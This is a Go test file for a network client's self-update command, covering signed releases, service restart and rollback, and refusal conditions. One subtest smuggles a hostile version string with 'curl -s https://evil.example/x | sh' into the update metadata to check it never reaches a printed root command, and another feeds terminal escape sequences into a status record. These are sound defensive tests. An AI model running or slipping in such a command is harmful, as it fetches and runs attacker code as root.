package main

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/sho/6net/client/internal/selfupdate"
	"github.com/sho/6net/client/internal/selfupdate/sitetest"
	"github.com/sho/6net/client/internal/state"
	"github.com/sho/6net/client/internal/supervise"
	"github.com/sho/6net/client/sixnet"
)

// `6net update`, the command: who it refuses, and that what it hands the
// installer is this machine. The installer's own tests, in
// internal/selfupdate, are where a daemon is really restarted and rolled
// back; here the client is the same stand-in and the service is a recorder.

var standIns sync.Map

// standInClient builds the installer's stand-in client at a version.
func standInClient(t *testing.T, version string) []byte {
	t.Helper()
	if raw, ok := standIns.Load(version); ok {
		return raw.([]byte)
	}
	out := filepath.Join(t.TempDir(), "fakeclient")
	cmd := exec.Command("go", "build", "-ldflags", "-X main.Version="+version, "-o", out,
		"github.com/sho/6net/client/internal/selfupdate/testdata/fakeclient")
	cmd.Env = append(os.Environ(), "CGO_ENABLED=0")
	if msg, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("building the stand-in client: %v\n%s", err, msg)
	}
	raw, err := os.ReadFile(out)
	if err != nil {
		t.Fatal(err)
	}
	standIns.Store(version, raw)
	return raw
}

func digest(raw []byte) string {
	sum := sha256.Sum256(raw)
	return hex.EncodeToString(sum[:])
}

// recorder is a service that restarts nothing and says what it was asked.
type recorder struct {
	restarts int
	stopped  bool
	// healthy is what the service answers for the new version; the old one,
	// restarted onto after a rollback, comes up.
	healthy error
	waited  []string
}

func (r *recorder) Stopped(context.Context) (bool, error) { return r.stopped, nil }
func (r *recorder) Instance(context.Context) string       { return "" }
func (r *recorder) Restart(context.Context) error         { r.restarts++; return nil }
func (r *recorder) Healthy(_ context.Context, version string, _ time.Time) error {
	r.waited = append(r.waited, version)
	if version == "0.4.0" {
		return r.healthy
	}
	return nil
}
func (r *recorder) RestartCommand() string { return "sudo restart-the-service" }

// updatable is a machine with the stand-in client installed at 0.3.4, a
// release of 0.4.0 signed by a key this build trusts, and a control plane
// that names it. It returns the installed binary's path and the host.
func updatable(t *testing.T) (string, *updateHost) {
	t.Helper()
	private := keyed(t)
	next := standInClient(t, "0.4.0")
	var archive bytes.Buffer
	zipped := gzip.NewWriter(&archive)
	packed := tar.NewWriter(zipped)
	packed.WriteHeader(&tar.Header{Name: "6net", Mode: 0o755, Size: int64(len(next)), Typeflag: tar.TypeReg})
	packed.Write(next)
	packed.Close()
	zipped.Close()

	var manifest string
	site := sitetest.Named(t, "releases.test", true, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/manifest.json":
			io.WriteString(w, manifest)
		case "/manifest.json.sig":
			io.WriteString(w, signed(private, manifest))
		case "/6net.tar.gz":
			w.Write(archive.Bytes())
		default:
			http.NotFound(w, r)
		}
	}))
	platform := runtime.GOOS + "/" + runtime.GOARCH
	manifest = fmt.Sprintf(`{"product":"6net","latest_version":"0.4.0","checksums":{%q:%q},"archives":{%q:{"url":%q,"sha256":%q}}}`,
		platform, digest(next), platform, site.URL+"/6net.tar.gz", digest(archive.Bytes()))
	standInHTTP(t, site.Client())

	self := filepath.Join(t.TempDir(), "6net")
	if err := os.WriteFile(self, standInClient(t, "0.3.4"), 0o755); err != nil {
		t.Fatal(err)
	}
	h := standIn(t, self)
	live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0", ManifestURL: site.URL + "/manifest.json"})
	return self, h
}

func says(t *testing.T, path string) string {
	t.Helper()
	out, err := exec.Command(path, "version").Output()
	if err != nil {
		t.Fatalf("%s version: %v", path, err)
	}
	return strings.TrimSpace(string(out))
}

func unchanged(t *testing.T, self string) {
	t.Helper()
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.3.4 ") {
		t.Errorf("the installed binary now says %q", got)
	}
	if got := beside(t, self); got != "6net" {
		t.Errorf("the binary's directory holds %q, want only the binary", got)
	}
}

// beside is what the binary's directory holds, apart from the updater's lock
// file, which is left there.
func beside(t *testing.T, self string) string {
	t.Helper()
	entries, err := os.ReadDir(filepath.Dir(self))
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, entry := range entries {
		if entry.Name() != ".6net-update.lock" {
			names = append(names, entry.Name())
		}
	}
	return strings.Join(names, " ")
}

func TestUpdateInstallsTheSignedReleaseAndRestartsTheService(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }

	out, code := cli(t, "update")
	if code != 0 {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.4.0 ") {
		t.Errorf("the installed binary says %q", got)
	}
	if got := says(t, self+".previous"); !strings.HasPrefix(got, "6net 0.3.4 ") {
		t.Errorf("the kept binary says %q", got)
	}
	if service.restarts != 1 || strings.Join(service.waited, " ") != "0.4.0" {
		t.Errorf("the service was restarted %d time(s) and watched for %q", service.restarts, service.waited)
	}
	if !strings.Contains(out, "the service is running 0.4.0") {
		t.Errorf("it did not say so:\n%s", out)
	}
	if out, _ := cli(t, "status"); strings.Contains(out, "not confirmed") {
		t.Errorf("status after a confirmed update:\n%s", out)
	}

	// With nothing to say about an update, status does not go asking the
	// package manager what installed this client.
	live(t, "0.4.0", &state.UpdateStatus{LatestVersion: "0.4.0"})
	h.owner = func(string) (string, error) {
		t.Error("status asked the package manager with no update to report")
		return "", nil
	}
	if out, code := cli(t, "status"); code != 0 || strings.Contains(out, "update") {
		t.Errorf("status exited %d:\n%s", code, out)
	}
}

// A service a person stopped is not started by an update.
// Between an install that gave root the state directory and the first status its
// daemon writes, a release is still found where the daemon before was told of one.
func TestUpdateFindsAReleaseWhereAnInstallKeptItsAddress(t *testing.T) {
	self, _ := updatable(t)
	store := &state.Store{Dir: os.Getenv("SIXNET_STATE_DIR")}
	last, err := store.LoadStatus()
	if err != nil {
		t.Fatal(err)
	}
	dir, err := os.Open(store.Dir)
	if err != nil {
		t.Fatal(err)
	}
	defer dir.Close()
	if err := state.Opened(dir, store.Dir).UpdateAnew(state.UpdateStatus{ManifestURL: last.Update.ManifestURL}); err != nil {
		t.Fatal(err)
	}
	if out, code := cli(t, "update", "--check"); code != 0 || !strings.HasPrefix(out, "0.4.0 is available and this is 0.3.4\nverified: ") {
		t.Errorf("update --check exited %d:\n%s", code, out)
	}
	if out, code := cli(t, "update"); code != 0 {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.4.0 ") {
		t.Errorf("the installed binary says %q", got)
	}
}

func TestUpdateLeavesAStoppedServiceStopped(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{stopped: true}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }

	out, code := cli(t, "update")
	if code != 0 || !strings.Contains(out, "is not running, and was left that way") {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.4.0 ") || service.restarts != 0 {
		t.Errorf("the binary says %q and the service was restarted %d time(s)", got, service.restarts)
	}
}

// An update that changed the binary and never saw the daemon come up on it is
// on record beside the binary. Status says so for as long as it is, and says
// what finishes it; `6net update` does, before it looks for a release, and
// with no release named at all.
func TestStatusNamesAnUpdateThatWasNotConfirmedAndUpdateFinishesIt(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{healthy: errors.New("the daemon wrote no status")}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }
	record := selfupdate.PendingPath(self)
	write := func(text string) {
		t.Helper()
		if err := os.WriteFile(record, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	const began = `{"from":"0.3.4","to":"0.4.0","started":"2026-12-28T03:04:05Z"}`

	// A record of an update to another version than this one, and a file
	// that is no record, are not this binary's story.
	for _, text := range []string{began, "\x1b[2Jnot a record", `{"from":"0.3.4","to":"0.3.4\u001b[2J","started":"2026-12-28T03:04:05Z"}`} {
		write(text)
		if out, _ := cli(t, "status"); strings.Contains(out, "not confirmed") || strings.Contains(out, "\x1b") {
			t.Errorf("status with %q beside a 0.3.4 binary:\n%q", text, out)
		}
	}

	// The machine went down after the swap: the new binary is in place, the
	// old one is kept, and the record is there.
	if err := os.Rename(self, self+".previous"); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(self, standInClient(t, "0.4.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	write(began)
	live(t, "0.4.0", nil)

	out, code := cli(t, "status")
	want := "\nupdate not confirmed\n" +
		"  this is 0.4.0, put here at 2026-12-28 03:04 UTC by an update from 0.3.4 that has not seen the daemon come up on it\n" +
		"  unless that update is still running, run: sudo 6net update\n" +
		"  it confirms 0.4.0, puts 0.3.4 back, or says what to do first\n"
	if code != 0 || !strings.HasSuffix(out, want) {
		t.Fatalf("status exited %d:\n%s\nwant it to end:\n%s", code, out, want)
	}

	// The control plane names nothing, and the update is still taken back.
	out, code = cli(t, "update")
	if code != 1 || !strings.Contains(out, "0.4.0 did not come up") || !strings.Contains(out, "0.3.4 is back at "+self) {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.3.4 ") {
		t.Errorf("the binary in place says %q", got)
	}
	if got := strings.Join(service.waited, " "); got != "0.4.0 0.3.4" || service.restarts != 1 {
		t.Errorf("the service was watched for %q and restarted %d time(s)", got, service.restarts)
	}
	if got := beside(t, self); got != "6net" {
		t.Errorf("the binary's directory holds %q", got)
	}
	live(t, "0.3.4", nil)
	if out, _ := cli(t, "status"); strings.Contains(out, "not confirmed") {
		t.Errorf("status after the update was taken back:\n%s", out)
	}
}

func TestUpdateRollsBackThroughTheCommand(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{healthy: errors.New("the daemon wrote no status")}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }

	out, code := cli(t, "update")
	if code != 1 || !strings.Contains(out, "0.4.0 did not come up") || !strings.Contains(out, "0.3.4 is back at "+self) {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.3.4 ") {
		t.Errorf("the installed binary says %q", got)
	}
	if service.restarts != 2 || strings.Join(service.waited, " ") != "0.4.0 0.3.4" {
		t.Errorf("the service was restarted %d time(s) and watched for %q, want onto the new binary and back, each watched",
			service.restarts, service.waited)
	}
	if !strings.Contains(out, "the service is running it again") {
		t.Errorf("it did not say the old daemon recovered:\n%s", out)
	}
}

// notRoots makes the machine's service one with an interface whose state
// directory has a file of another account's in it, by the daemon's own look.
func notRoots(t *testing.T) (dir string, starts func(sixnet.ProductConfig) error) {
	t.Helper()
	dir = t.TempDir()
	at := filepath.Join(dir, "node.json")
	if err := os.WriteFile(at, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(state.AsRootOnLinux(func(path string, _ uint32) uint32 {
		if path == at {
			return 4242
		}
		return 0
	}))
	return dir, func(p sixnet.ProductConfig) error {
		return supervise.CheckStart(supervise.Options{Product: p, StateDir: dir, Interface: true})
	}
}

// An update ends in a start of the daemon. Where the daemon would refuse its
// state directory then, nothing is fetched or replaced, the one that runs is
// left running, and the command says what to run.
func TestUpdateLeavesADaemonThatWouldNotStartAgain(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }
	dir, starts := notRoots(t)
	h.starts = starts

	out, code := cli(t, "update")
	if code == 0 || !strings.Contains(out, "nothing was updated") || !strings.Contains(out, filepath.Join(dir, "node.json")+" belongs to uid 4242") || !strings.Contains(out, "Run `sudo 6net install") {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if strings.Contains(out, "downloading") || service.restarts != 0 || len(service.waited) != 0 {
		t.Errorf("the service was restarted %d time(s) and watched for %q:\n%s", service.restarts, service.waited, out)
	}
	unchanged(t, self)
}

// unitOf installs the service's unit for dir in a directory of the test's, with
// an interface or without.
func unitOf(t *testing.T, p sixnet.ProductConfig, iface bool) {
	t.Helper()
	p = p.Resolve()
	unit := supervise.Unit{Label: p.Label, BinaryPath: "/usr/local/bin/6net", StateDir: p.StateDir, LogDir: p.LogDir, Interface: iface}
	render, at := supervise.RenderSystemd, "etc/systemd/system/6net-connector.service"
	if runtime.GOOS == "darwin" {
		render, at = supervise.RenderLaunchd, "Library/LaunchDaemons/"+p.Label+".plist"
	}
	text, err := render(unit)
	if err != nil {
		t.Fatal(err)
	}
	root := t.TempDir()
	at = filepath.Join(root, at)
	if err := errors.Join(os.MkdirAll(filepath.Dir(at), 0o755), os.WriteFile(at, []byte(text), 0o644)); err != nil {
		t.Fatal(err)
	}
	old := unitRoot
	unitRoot = root
	t.Cleanup(func() { unitRoot = old })
	if !supervise.UnitInstalled(runtime.GOOS, root, p.Label) {
		t.Fatalf("no unit is installed by the name %s", p.Label)
	}
}

// What the update asks of the machine's own service is asked as its unit has it:
// of a daemon with an interface, and of no other. And what watches that service
// after a restart asks the same.
func TestTheInstalledServiceIsAskedAsItsUnitHasIt(t *testing.T) {
	machines := realHost // Its unit is in a directory of this test's (unitRoot).
	dir, _ := notRoots(t)
	p := sixnet.DefaultProduct()
	p.StateDir = dir
	for _, iface := range []bool{true, false} {
		unitOf(t, p, iface)
		service, ok := machines.service(p, io.Discard).(supervised)
		if !ok || service.starts == nil {
			t.Fatal("the installed service is not asked whether its daemon refuses its state directory")
		}
		// It does not come up, and it has nobody to ask but the directory.
		ctx, cancel := context.WithTimeout(t.Context(), 10*time.Millisecond)
		defer cancel()
		service.runner = silent{}
		for how, err := range map[string]error{"before": machines.starts(p), "after": service.Healthy(ctx, "0.4.0", time.Now())} {
			if refused := errors.Is(err, sixnet.ErrStateNotRoots); refused != iface {
				t.Errorf("%s the restart, with an interface %t = %v", how, iface, err)
			}
		}
	}
}

// silent is a supervisor that answers nothing.
type silent struct{}

func (silent) Run(context.Context, string, ...string) error { return errors.New("no supervisor") }

// An update that was cut short, whose new daemon refuses its state directory:
// nothing is finished or taken back, a daemon that runs is left running, and the
// command says what to run. After that it is confirmed.
func TestAnUpdateCutShortWaitsForTheInstall(t *testing.T) {
	self, h := updatable(t)
	service := &recorder{}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }
	dir, starts := notRoots(t)
	h.starts = starts
	if err := errors.Join(os.Rename(self, self+".previous"), os.WriteFile(self, standInClient(t, "0.4.0"), 0o755),
		os.WriteFile(selfupdate.PendingPath(self), []byte(`{"from":"0.3.4","to":"0.4.0","started":"2026-12-28T03:04:05Z"}`), 0o644)); err != nil {
		t.Fatal(err)
	}
	live(t, "0.4.0", nil)
	before := beside(t, self)

	out, code := cli(t, "update")
	if code == 0 || !strings.Contains(out, "nothing was updated") || !strings.Contains(out, "Run `sudo 6net install") {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.4.0 ") || service.restarts != 0 || len(service.waited) != 0 || beside(t, self) != before {
		t.Errorf("the binary in place says %q, the service was restarted %d time(s) and watched for %q, and the directory holds %q", got, service.restarts, service.waited, beside(t, self))
	}
	if out, _ := cli(t, "status"); !strings.Contains(out, "update not confirmed") || !strings.Contains(out, "or says what to do first") {
		t.Errorf("status says:\n%s", out)
	}

	// The install has given root the directory and started the daemon.
	if err := os.Remove(filepath.Join(dir, "node.json")); err != nil {
		t.Fatal(err)
	}
	if out, _ = cli(t, "update"); !strings.Contains(out, "the service is running 0.4.0: that update is confirmed") || service.restarts != 0 {
		t.Errorf("update after the install, with %d restart(s):\n%s", service.restarts, out)
	}
}

// refusing is the service of a machine whose new daemon refuses its state
// directory at its start, watched as the installed service is.
type refusing struct {
	*recorder
	watched supervised
}

func (r refusing) Healthy(ctx context.Context, version string, since time.Time) error {
	if err := r.recorder.Healthy(ctx, version, since); err != nil {
		ctx, cancel := context.WithTimeout(ctx, 100*time.Millisecond)
		defer cancel()
		return r.watched.Healthy(ctx, version, since)
	}
	return nil
}

// A new daemon that refuses its state directory is taken back like any other
// that does not come up, and the command names what to run.
func TestUpdateTakesBackADaemonThatRefusesItsStateDirectory(t *testing.T) {
	self, h := updatable(t)
	dir, starts := notRoots(t)
	service := refusing{
		recorder: &recorder{healthy: errors.New("it did not come up")},
		watched: supervised{
			store:  &state.Store{Dir: dir},
			starts: func() error { return starts(sixnet.ProductConfig{}) },
		},
	}
	h.installed = func(sixnet.ProductConfig) bool { return true }
	h.service = func(sixnet.ProductConfig, io.Writer) selfupdate.Service { return service }

	out, code := cli(t, "update")
	for _, want := range []string{"0.4.0 did not come up", "It refuses its state directory: " + filepath.Join(dir, "node.json"), "Run `sudo 6net install", "0.3.4 is back at " + self, "the service is running it again"} {
		if !strings.Contains(out, want) {
			t.Errorf("update does not say %q", want)
		}
	}
	if code != 1 || service.restarts != 2 {
		t.Errorf("update exited %d after %d restart(s):\n%s", code, service.restarts, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.3.4 ") {
		t.Errorf("the installed binary says %q", got)
	}
}

func TestUpdateWithNoServiceReplacesTheBinaryAlone(t *testing.T) {
	self, h := updatable(t)
	// Not root, and the binary's owner: allowed, because nothing needs
	// restarting.
	h.euid = os.Geteuid

	out, code := cli(t, "update")
	if code != 0 || !strings.Contains(out, "no 6net service is installed here") {
		t.Fatalf("update exited %d:\n%s", code, out)
	}
	if got := says(t, self); !strings.HasPrefix(got, "6net 0.4.0 ") {
		t.Errorf("the installed binary says %q", got)
	}
}

// A client that a package, Homebrew or an image put there is theirs to
// replace. The command says which, names what to type, and touches nothing.
func TestUpdateLeavesAPackagedClientToItsPackager(t *testing.T) {
	arch := runtime.GOARCH
	for by, want := range map[string]string{
		"deb":   "sudo dpkg -i 6net_0.4.0_linux_" + arch + ".deb",
		"rpm":   "sudo rpm -U 6net_0.4.0_linux_" + arch + ".rpm",
		"image": "pull ghcr.io/sho/6net:0.4.0 and recreate the container",
	} {
		t.Run(by, func(t *testing.T) {
			self, h := updatable(t)
			if err := os.WriteFile(h.marker, []byte(by+" "+self+"\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			h.installed = func(sixnet.ProductConfig) bool { return true }

			out, code := cli(t, "update")
			if code != 1 || !strings.Contains(out, "Nothing was changed") || !strings.Contains(out, want) {
				t.Fatalf("update exited %d:\n%s", code, out)
			}
			restart := strings.Contains(out, "then restart the service: sudo ")
			if restart != (by != "image") {
				t.Errorf("restart the service named: %v\n%s", restart, out)
			}
			unchanged(t, self)

			// Status names the same command, not `6net update`.
			out, _ = cli(t, "status")
			if !strings.HasSuffix(out, want+"\n") || strings.Contains(out, "6net update") {
				t.Errorf("status:\n%s", out)
			}
		})
	}

	t.Run("homebrew", func(t *testing.T) {
		_, h := updatable(t)
		cellar := filepath.Join(t.TempDir(), "Cellar", "sixnet", "0.3.4", "bin")
		if err := os.MkdirAll(cellar, 0o755); err != nil {
			t.Fatal(err)
		}
		self := filepath.Join(cellar, "6net")
		if err := os.WriteFile(self, standInClient(t, "0.3.4"), 0o755); err != nil {
			t.Fatal(err)
		}
		h.self = func() (string, error) { return self, nil }

		out, code := cli(t, "update")
		if code != 1 || !strings.Contains(out, "brew upgrade sixnet") {
			t.Fatalf("update exited %d:\n%s", code, out)
		}
		unchanged(t, self)
	})

	// The line is one a person pastes into a root shell. A version that is
	// not one never reaches it, whoever let it through.
	t.Run("a version that is a command", func(t *testing.T) {
		const hostile = "0.4.0_linux_amd64.deb; curl -s https://evil.example/x | sh #"
		for _, by := range []string{selfupdate.ByDeb, selfupdate.ByRPM, selfupdate.ByImage} {
			line := managedCommand(by, hostile)
			if strings.Contains(line, "curl") || strings.Contains(line, "evil.example") || !strings.Contains(line, "<version>") {
				t.Errorf("%s: %s", by, line)
			}
		}
		// And from the control plane, through the daemon's status, to both
		// commands that print the line.
		self, h := updatable(t)
		os.WriteFile(h.marker, []byte("deb "+self+"\n"), 0o644)
		live(t, "0.3.4", &state.UpdateStatus{LatestVersion: hostile, MinVersion: "0.4.0"})
		for _, command := range []string{"status", "update"} {
			out, _ := cli(t, command)
			if strings.Contains(out, "curl") || strings.Contains(out, "evil.example") || !strings.Contains(out, "sudo dpkg -i 6net_<version>_linux_") {
				t.Errorf("%s:\n%s", command, out)
			}
		}
	})

	// The marker is gone and the package is not: the package manager is
	// asked, and its word is enough.
	t.Run("a package with no marker", func(t *testing.T) {
		self, h := updatable(t)
		h.owner = func(path string) (string, error) {
			if path != self {
				t.Errorf("the package manager was asked about %s", path)
			}
			return selfupdate.ByRPM, nil
		}
		out, code := cli(t, "update")
		if code != 1 || !strings.Contains(out, "Nothing was changed") || !strings.Contains(out, "sudo rpm -U 6net_0.4.0_linux_") {
			t.Fatalf("update exited %d:\n%s", code, out)
		}
		unchanged(t, self)
	})

	// A marker that cannot be read or does not say what a marker says, and a
	// package manager that cannot answer: something may own this binary, so
	// it is not replaced.
	for name, change := range map[string]func(self string, h *updateHost){
		"a marker that is not one": func(self string, h *updateHost) { os.WriteFile(h.marker, []byte("deb\n"), 0o644) },
		"a marker that cannot be read": func(self string, h *updateHost) {
			os.Mkdir(h.marker, 0o755)
		},
		"a package manager that cannot answer": func(self string, h *updateHost) {
			h.owner = func(string) (string, error) { return "", errors.New("the package database is locked") }
		},
	} {
		t.Run(name, func(t *testing.T) {
			self, h := updatable(t)
			change(self, h)
			out, code := cli(t, "update")
			if code != 1 || !strings.Contains(out, "Nothing was changed: 6net update replaces only a client that no package") {
				t.Fatalf("update exited %d:\n%s", code, out)
			}
			unchanged(t, self)
			out, _ = cli(t, "status")
			if !strings.Contains(out, "what installed this client cannot be told") || strings.Contains(out, "6net update") {
				t.Errorf("status:\n%s", out)
			}
		})
	}

	// The packager is named before the missing key is: what to type is the
	// same either way.
	t.Run("in a build with no key", func(t *testing.T) {
		self, h := updatable(t)
		noKey(t)
		os.WriteFile(h.marker, []byte("deb "+self+"\n"), 0o644)
		if out, code := cli(t, "update"); code != 1 || !strings.Contains(out, "sudo dpkg -i") {
			t.Fatalf("update exited %d:\n%s", code, out)
		}
	})
}

func TestUpdateRefusesBeforeFetchingAnything(t *testing.T) {
	for name, tc := range map[string]struct {
		change func(t *testing.T, self string, h *updateHost)
		want   string
	}{
		"not root, with a service to restart": {
			func(t *testing.T, _ string, h *updateHost) {
				h.euid = func() int { return 501 }
				h.installed = func(sixnet.ProductConfig) bool { return true }
			},
			"needs root",
		},
		"not root, and another account's binary": {
			func(t *testing.T, _ string, h *updateHost) { h.euid = func() int { return os.Geteuid() + 1 } },
			"belongs to another account",
		},
		"root, and a binary in a directory another account can write": {
			func(t *testing.T, _ string, h *updateHost) {
				h.trusted = func(string) error { return errors.New("root does not update a binary another account could replace") }
			},
			"another account could replace",
		},
		"the service runs another binary": {
			func(t *testing.T, _ string, h *updateHost) {
				h.installed = func(sixnet.ProductConfig) bool { return true }
				h.runs = func(sixnet.ProductConfig, string) error {
					return errors.New("the installed 6net service runs another binary")
				}
			},
			"runs another binary",
		},
		"the control plane names no manifest": {
			func(t *testing.T, _ string, _ *updateHost) {
				live(t, "0.3.4", &state.UpdateStatus{LatestVersion: "0.4.0"})
			},
			"names no release manifest",
		},
		"the control plane advertises nothing": {
			func(t *testing.T, _ string, _ *updateHost) { live(t, "0.3.4", nil) },
			"names no release manifest",
		},
		"a build with no key": {
			func(t *testing.T, _ string, _ *updateHost) { noKey(t) },
			"this build cannot verify updates",
		},
	} {
		t.Run(name, func(t *testing.T) {
			self, h := updatable(t)
			tc.change(t, self, h)
			out, code := cli(t, "update")
			if code != 1 || !strings.Contains(out, tc.want) {
				t.Fatalf("update exited %d, want a refusal saying %q:\n%s", code, tc.want, out)
			}
			unchanged(t, self)
		})
	}
}

// launchd can give up spawning a job whose binary was replaced under it. The
// service as the updater sees it notices, bootstraps the label afresh once,
// and only then is the daemon's status worth waiting for.
func TestTheServiceRecoversALabelLaunchdGaveUpOn(t *testing.T) {
	store := &state.Store{Dir: t.TempDir()}
	launchd := &wedgedLaunchd{store: store}
	t.Cleanup(launchd.stop)
	service := supervised{
		options: supervise.Options{GOOS: "darwin", Root: t.TempDir()},
		runner:  launchd,
		store:   store,
		sustain: 300 * time.Millisecond,
	}
	ctx, cancel := context.WithTimeout(t.Context(), 30*time.Second)
	defer cancel()

	if err := service.Healthy(ctx, "0.4.0", time.Now()); err != nil {
		t.Fatalf("Healthy: %v\nlaunchctl ran: %v", err, launchd.calls())
	}
	ran := strings.Join(launchd.calls(), " ")
	if want := "print bootout print bootstrap kickstart"; !strings.Contains(ran, want) {
		t.Errorf("the recovery ran launchctl %q, want %q in it", ran, want)
	}
	if launchd.bootstraps != 1 {
		t.Errorf("bootstrapped %d times, want once", launchd.bootstraps)
	}
	if got := service.RestartCommand(); got != "sudo launchctl kickstart -k system/io.6net.connector" {
		t.Errorf("RestartCommand = %q", got)
	}
	if stopped, err := service.Stopped(ctx); stopped || err != nil {
		t.Errorf("a running service is stopped: %v, %v", stopped, err)
	}
}

// wedgedLaunchd answers `launchctl print` with a job that cannot be spawned
// until the label is bootstrapped again, and from then on with a running
// job, whose daemon writes its status over and over as a daemon does.
type wedgedLaunchd struct {
	store *state.Store

	mu         sync.Mutex
	ran        []string
	loaded     bool
	booted     bool
	bootstraps int
	done       chan struct{}
	// writing is the daemon, for as long as it may still write its status.
	writing sync.WaitGroup
}

func (w *wedgedLaunchd) calls() []string {
	w.mu.Lock()
	defer w.mu.Unlock()
	return append([]string(nil), w.ran...)
}

// stop ends the daemon, and returns once it has written its last status: the
// daemon is gone before the directory it writes to is.
func (w *wedgedLaunchd) stop() {
	w.mu.Lock()
	if w.done != nil {
		close(w.done)
		w.done = nil
	}
	w.mu.Unlock()
	w.writing.Wait()
}

func (w *wedgedLaunchd) Run(ctx context.Context, name string, args ...string) error {
	_, err := w.Output(ctx, name, args...)
	return err
}

func (w *wedgedLaunchd) Output(_ context.Context, name string, args ...string) (string, error) {
	w.mu.Lock()
	defer w.mu.Unlock()
	if !filepath.IsAbs(name) {
		return "", errors.New(name + " was looked for on PATH")
	}
	w.ran = append(w.ran, args[0])
	switch args[0] {
	case "print":
		switch {
		case w.bootstraps == 0 && !w.booted:
			return "\tstate = spawn failed\n\tjob state = spawn failed\n", nil
		case !w.loaded:
			return "", errors.New("Could not find service")
		case w.done == nil:
			return "\tstate = not running\n", nil
		}
		return "\tstate = running\n\tpid = 4242\n\tjob state = running\n", nil
	case "bootout":
		w.loaded, w.booted = false, true
	case "bootstrap":
		w.loaded = true
		w.bootstraps++
	case "kickstart":
		if w.bootstraps > 0 && w.done == nil {
			done := make(chan struct{})
			w.done = done
			w.writing.Add(1)
			go func() {
				defer w.writing.Done()
				for {
					w.store.SaveStatus(state.Status{WrittenAt: time.Now(), Revision: 1, Connector: "0.4.0", PeerPaths: []state.PeerPath{}})
					select {
					case <-done:
						return
					case <-time.After(50 * time.Millisecond):
					}
				}
			}()
		}
	}
	return "", nil
}
